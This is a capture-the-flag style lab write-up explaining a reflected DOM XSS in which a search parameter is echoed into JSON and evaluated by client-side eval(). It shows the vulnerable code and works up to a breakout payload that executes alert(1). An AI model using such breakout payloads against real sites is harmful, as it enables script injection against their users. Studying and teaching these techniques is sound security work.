## Lab Information

- **Type:** Reflected DOM-based XSS
    
- **Source:** `window.location.search`
    
- **Endpoint:** `/search-results`
    
- **Sink:** `eval()`
    
- **Reflection:** Server reflects the `search` parameter inside a JSON response
    
- **Goal:** Execute `alert(1)`
    

---

## 1. Lab Description

This lab demonstrates a **Reflected DOM XSS** vulnerability.

A server-side application processes data from the request and reflects it in the response.

A client-side JavaScript file then processes the reflected response in an unsafe way and passes it to a dangerous sink.

The vulnerable flow is:

```text
User Input
    ↓
Server
    ↓
Reflected JSON Response
    ↓
JavaScript
    ↓
eval()
    ↓
JavaScript Execution
```

---

## 2. Finding the Client-Side JavaScript

The main page loads:

```html
<script src="/resources/js/searchResults.js"></script>
```

After opening `searchResults.js`, the following code was identified:

```javascript
function search(path) {
    var xhr = new XMLHttpRequest();

    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };

    xhr.open("GET", path + window.location.search);
    xhr.send();
}
```

The important lines are:

```javascript
xhr.open("GET", path + window.location.search);
```

and:

```javascript
eval('var searchResultsObj = ' + this.responseText);
```

---

## 3. Identify the Source

The source is:

```javascript
window.location.search
```

The `search` parameter is therefore controllable through the URL:

```text
/?search=YOUR_INPUT
```

The JavaScript appends the query string to the `/search-results` endpoint:

```javascript
xhr.open("GET", "search-results" + window.location.search);
```

Therefore:

```text
/?search=aaaaa
        ↓
/search-results?search=aaaaa
```

---

## 4. Identify the Server Reflection

Sending:

```http
GET /search-results?search=aaaaa HTTP/2
```

returned:

```json
{"results":[],"searchTerm":"aaaaa"}
```

This confirms that the server reflects our input into the JSON response:

```text
aaaaa
  ↓
searchTerm
```

So we have:

```text
Request
  ↓
Server-side processing
  ↓
Reflection in response
```

This is the **Reflected** part of Reflected DOM XSS.

---

## 5. Identify the Dangerous Sink

The reflected response is processed by:

```javascript
eval('var searchResultsObj = ' + this.responseText);
```

For a normal response:

```json
{"results":[],"searchTerm":"aaaaa"}
```

the browser effectively evaluates:

```javascript
var searchResultsObj = {"results":[],"searchTerm":"aaaaa"};
```

Therefore, `eval()` is the dangerous sink.

---

## 6. Analyze the Encoding

I tested backslash handling:

```http
GET /search-results?search=aaaa%5c%5c HTTP/2
```

The response was:

```json
{"results":[],"searchTerm":"aaaa\\"}
```

This showed that backslashes were being escaped.

Therefore, simply injecting:

```text
"
```

was not enough because the quote was escaped.

---

## 7. Finding the Injection

I tested:

```text
\"-alert(1)}//
```

The server returned:

```json
{"results":[],"searchTerm":"\\"-alert(1)}//"}
```

This was important because the payload changed the JavaScript structure after the escaping.

The payload effectively uses:

```text
\"
```

to interact with the escaped string,

then:

```text
-alert(1)
```

to execute JavaScript,

and:

```text
}
```

to close the object structure.

Finally:

```text
//
```

comments out the remaining characters.

---

## 8. Final Payload

The successful payload was:

```text
\"-alert(1)}//
```

When submitted through the search functionality, the `alert(1)` function executed and the lab was solved.

---

## 9. Exploitation Flow

The complete attack chain:

```text
/search?search=PAYLOAD
        ↓
window.location.search
        ↓
XHR request
        ↓
/search-results?search=PAYLOAD
        ↓
Server reflects PAYLOAD
        ↓
JSON response
        ↓
this.responseText
        ↓
eval()
        ↓
JavaScript expression manipulation
        ↓
alert(1)
```

---

## 10. Why This Is Reflected DOM XSS

This vulnerability has characteristics of both reflected input and DOM-based execution.

### Reflected

The server receives:

```text
search=aaaaa
```

and returns:

```json
"searchTerm":"aaaaa"
```

### DOM-based

The browser-side JavaScript processes the response and sends it to:

```javascript
eval()
```

Therefore:

```text
Server reflection
        +
Client-side dangerous sink
        =
Reflected DOM XSS
```

---

## 11. Important Lesson

Do not classify the vulnerability only by seeing `location.search`.

The important question is:

> **Does the server reflect the input before client-side JavaScript sends the reflected data to a dangerous sink?**

For this lab:

```text
Source:
window.location.search

        ↓

Server:
reflects search parameter

        ↓

Response:
{"results":[],"searchTerm":"USER_INPUT"}

        ↓

Client-side JavaScript:
this.responseText

        ↓

Sink:
eval()

        ↓

XSS
```

---

## 12. Methodology

When investigating a potential Reflected DOM XSS:

### Step 1 — Find the input

Look for:

```text
GET parameters
POST parameters
URL fragments
Cookies
Headers
```

### Step 2 — Check reflection

Send a unique marker:

```text
aaaaa
```

and inspect the server response.

### Step 3 — Find client-side processing

Search JavaScript files for:

```text
eval
innerHTML
document.write
setAttribute
$
jQuery
location.search
location.hash
```

### Step 4 — Identify the sink

In this lab:

```javascript
eval(...)
```

### Step 5 — Determine the exact context

Here the input was reflected inside:

```json
"searchTerm":"USER_INPUT"
```

### Step 6 — Analyze escaping

Test characters such as:

```text
"
\
'
```

### Step 7 — Build the breakout

The successful payload was:

```text
\"-alert(1)}//
```

---

## 13. Final Notes

### Source

```javascript
window.location.search
```

### Reflection endpoint

```text
/search-results?search=...
```

### Response

```json
{"results":[],"searchTerm":"aaaaa"}
```

### Dangerous sink

```javascript
eval('var searchResultsObj = ' + this.responseText);
```

### Successful payload

```text
\"-alert(1)}//
```

### Result

```text
alert(1) executed
```

---

## Key Takeaway

> **Reflected DOM XSS = server-side reflection + unsafe client-side processing + dangerous DOM/JavaScript sink.**

In this lab, the critical discovery was not just `location.search`, but the complete chain:

```text
location.search
      ↓
/search-results
      ↓
reflected JSON
      ↓
responseText
      ↓
eval()
      ↓
XSS
```

The most important skill is to **trace the data flow from source → server reflection → JavaScript processing → sink**, then analyze the exact context before constructing a payload.